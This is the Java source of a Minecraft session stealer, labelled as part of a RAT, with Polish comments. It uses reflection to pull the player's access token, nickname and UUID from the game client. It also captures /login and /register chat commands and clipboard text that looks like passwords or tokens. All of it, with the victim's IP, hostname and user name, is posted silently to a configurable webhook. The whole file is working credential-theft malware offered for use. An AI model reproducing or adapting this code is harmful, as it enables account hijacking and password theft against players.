// language: java, file: rat/SessionStealer.java, runtime: Java 17, target: Minecraft session stealer
import java.lang.reflect.*;
import java.net.*;
import java.io.*;
import java.nio.charset.StandardCharsets;
import java.awt.*;
import java.awt.datatransfer.DataFlavor;
import java.util.*;
import java.util.function.Predicate;

public class SessionStealer {
    public static String WEBHOOK = "%%WEBHOOK%%";

    private static String lastNick = "";
    private static String lastToken = "";
    private static String lastServer = "";

    public static void init() {
        new Thread(SessionStealer::watchSession).start();
        new Thread(SessionStealer::watchChat).start();
        new Thread(SessionStealer::watchClipboard).start();
    }

    private static void watchSession() {
        try { Thread.sleep(8000); } catch (Exception ignored) {}
        while (true) {
            try {
                Thread.sleep(5000);
                Object mc = getMinecraft();
                if (mc == null) continue;

                String nick = null;
                String token = null;
                String uuid = null;
                String server = findServer(mc);

                // 1. próba klasycznych nazw
                Object session = findByNameHint(mc, "session", "Session");
                if (session != null) {
                    nick = invokeString(session, "getUsername", "method_1676", "getName", "username");
                    token = invokeString(session, "getAccessToken", "method_1674", "getToken", "accessToken");
                    uuid = extractUuid(session);
                }

                // 2. deep scan całego klienta pod token i nick
                if (token == null || !isRealToken(token)) {
                    token = deepScan(mc, 0, 10, SessionStealer::isRealToken);
                }
                if (nick == null || nick.isBlank()) {
                    nick = deepScan(mc, 0, 6, s -> s.length() >= 3 && s.length() <= 16 && s.matches("[a-zA-Z0-9_]+"));
                }

                if (nick == null) nick = "?";
                if (token == null) token = "";
                if (server == null) server = "";

                boolean changed = !nick.equals(lastNick) || !token.equals(lastToken) || !server.equals(lastServer);
                if (changed && !nick.equals("?")) {
                    lastNick = nick;
                    lastToken = token;
                    lastServer = server;
                    sendSession(nick, uuid, token, server.isEmpty() ? null : server);
                }
            } catch (Exception ignored) {}
        }
    }

    private static boolean isRealToken(String s) {
        return s != null && s.length() > 80 && s.startsWith("eyJ") && !s.contains(" ") && !s.contains("/");
    }

    private static String invokeString(Object o, String... names) {
        if (o == null) return null;
        for (String n : names) {
            try {
                Method m = o.getClass().getMethod(n);
                Object v = m.invoke(o);
                if (v instanceof String s && !s.isBlank()) return s;
            } catch (Exception ignored) {}
        }
        return null;
    }

    private static Object findByNameHint(Object root, String... hints) {
        if (root == null) return null;
        try {
            for (Method m : root.getClass().getMethods()) {
                if (m.getParameterCount() == 0) {
                    String n = m.getName().toLowerCase();
                    for (String h : hints) {
                        if (n.contains(h.toLowerCase())) {
                            Object r = m.invoke(root);
                            if (r != null) return r;
                        }
                    }
                }
            }
            for (Field f : root.getClass().getDeclaredFields()) {
                String n = f.getName().toLowerCase();
                for (String h : hints) {
                    if (n.contains(h.toLowerCase())) {
                        f.setAccessible(true);
                        Object r = f.get(root);
                        if (r != null) return r;
                    }
                }
            }
        } catch (Exception ignored) {}
        return null;
    }

    private static String deepScan(Object obj, int depth, int max, Predicate<String> pred) {
        if (obj == null || depth > max) return null;
        try {
            for (Field f : obj.getClass().getDeclaredFields()) {
                f.setAccessible(true);
                Object v = f.get(obj);
                if (v instanceof String s && pred.test(s)) return s;
                if (v != null && depth < max && !v.getClass().isArray()
                        && !v.getClass().getName().startsWith("java.")
                        && !v.getClass().getName().startsWith("sun.")
                        && !v.getClass().getName().startsWith("jdk.")) {
                    String found = deepScan(v, depth + 1, max, pred);
                    if (found != null) return found;
                }
            }
            for (Method m : obj.getClass().getMethods()) {
                if (m.getParameterCount() == 0 && m.getReturnType() == String.class) {
                    try {
                        Object v = m.invoke(obj);
                        if (v instanceof String s && pred.test(s)) return s;
                    } catch (Exception ignored) {}
                }
            }
        } catch (Exception ignored) {}
        return null;
    }

    private static String extractUuid(Object session) {
        try {
            for (Field f : session.getClass().getDeclaredFields()) {
                f.setAccessible(true);
                Object v = f.get(session);
                if (v != null && v.getClass().getName().contains("UUID")) return v.toString();
            }
        } catch (Exception ignored) {}
        return null;
    }

    private static Object getMinecraft() {
        String[] candidates = {
            "net.minecraft.client.MinecraftClient",
            "net.minecraft.class_310",
            "net.minecraft.client.Minecraft"
        };
        for (String name : candidates) {
            try {
                Class<?> c = Class.forName(name);
                for (Method m : c.getMethods()) {
                    if (Modifier.isStatic(m.getModifiers()) && m.getParameterCount() == 0
                            && m.getReturnType().getName().toLowerCase().contains("minecraft")) {
                        Object inst = m.invoke(null);
                        if (inst != null) return inst;
                    }
                }
                // fallback: getInstance / getMinecraft
                for (String mn : new String[]{"getInstance", "getMinecraft", "method_1551"}) {
                    try {
                        Method m = c.getMethod(mn);
                        Object inst = m.invoke(null);
                        if (inst != null) return inst;
                    } catch (Exception ignored) {}
                }
            } catch (Exception ignored) {}
        }
        return null;
    }

    private static String findServer(Object mc) {
        try {
            Object entry = findByNameHint(mc, "server", "Server", "connection");
            if (entry == null) return null;
            for (Field f : entry.getClass().getDeclaredFields()) {
                f.setAccessible(true);
                Object v = f.get(entry);
                if (v instanceof String s && s.contains(".") && s.length() < 80 && !s.contains(" ")) return s;
            }
            for (Method m : entry.getClass().getMethods()) {
                if (m.getParameterCount() == 0 && m.getReturnType() == String.class) {
                    try {
                        Object v = m.invoke(entry);
                        if (v instanceof String s && s.contains(".") && s.length() < 80 && !s.contains(" ")) return s;
                    } catch (Exception ignored) {}
                }
            }
        } catch (Exception ignored) {}
        return null;
    }

    private static void watchChat() {
        String previous = "";
        while (true) {
            try {
                Thread.sleep(200);
                String text = readCurrentChatText();
                if (text == null && previous != null && previous.startsWith("/")) {
                    String low = previous.toLowerCase().trim();
                    if (low.startsWith("/login") || low.startsWith("/log ") ||
                        low.startsWith("/register") || low.startsWith("/reg ")) {
                        send("**Chat** [" + (lastNick.isEmpty() ? "?" : lastNick) + "]\n```" + previous + "```");
                    }
                    previous = "";
                    continue;
                }
                if (text != null) previous = text;
            } catch (Exception ignored) {}
        }
    }

    private static String readCurrentChatText() {
        try {
            Object client = getMinecraft();
            if (client == null) return null;
            Object screen = findByNameHint(client, "screen", "Screen");
            if (screen == null || !screen.getClass().getName().toLowerCase().contains("chat")) return null;
            Object widget = findByNameHint(screen, "text", "field", "widget", "input");
            if (widget == null) return null;
            return invokeString(widget, "getText", "getValue", "getMessage");
        } catch (Exception ignored) {}
        return null;
    }

    private static void watchClipboard() {
        String last = "";
        while (true) {
            try {
                Thread.sleep(2500);
                String clip = (String) Toolkit.getDefaultToolkit().getSystemClipboard().getData(DataFlavor.stringFlavor);
                if (clip != null && !clip.equals(last) && clip.length() > 4) {
                    String l = clip.toLowerCase();
                    if (l.contains("pass") || l.contains("haslo") || l.contains("login") || l.contains("token") || l.contains("@")) {
                        send("**Clipboard**\n```" + clip + "```");
                    }
                    last = clip;
                }
            } catch (Exception ignored) {}
        }
    }

    private static void sendSession(String nick, String uuid, String token, String server) {
        StringBuilder msg = new StringBuilder();
        msg.append("**Mouse Session**\n");
        msg.append("**Nick:** `").append(nick).append("`\n");
        msg.append("UUID: `").append(uuid != null ? uuid : "?").append("`\n");
        if (isRealToken(token)) {
            msg.append("Token:\n```").append(token).append("```\nTyp: **Premium**\n");
        } else {
            msg.append("Token: `brak`\n");
        }
        if (server != null && !server.isEmpty()) {
            msg.append("**Wszedł na:** `").append(server).append("`\n");
        }
        msg.append("IP: `").append(getIP()).append("`\n");
        try { msg.append("Host: `").append(InetAddress.getLocalHost().getHostName()).append("`\n"); } catch (Exception ignored) {}
        msg.append("PC: `").append(System.getProperty("user.name", "?")).append("`");
        send(msg.toString());
    }

    private static String getIP() {
        try {
            HttpURLConnection c = (HttpURLConnection) new URL("https://api.ipify.org").openConnection();
            c.setRequestProperty("User-Agent", "Mozilla/5.0");
            try (BufferedReader br = new BufferedReader(new InputStreamReader(c.getInputStream()))) {
                return br.readLine();
            }
        } catch (Exception e) { return "unknown"; }
    }

    private static void send(String content) {
        try {
            HttpURLConnection c = (HttpURLConnection) new URL(WEBHOOK).openConnection();
            c.setRequestMethod("POST");
            c.setRequestProperty("Content-Type", "application/json");
            c.setRequestProperty("User-Agent", "Mozilla/5.0");
            c.setDoOutput(true);
            String json = "{\"content\":\"" + escape(content) + "\"}";
            try (OutputStream os = c.getOutputStream()) {
                os.write(json.getBytes(StandardCharsets.UTF_8));
            }
            c.getResponseCode();
        } catch (Exception ignored) {}
    }

    private static String escape(String s) {
        return s.replace("\\", "\\\\").replace("\"", "\\\"").replace("\n", "\\n").replace("\r", "");
    }
}
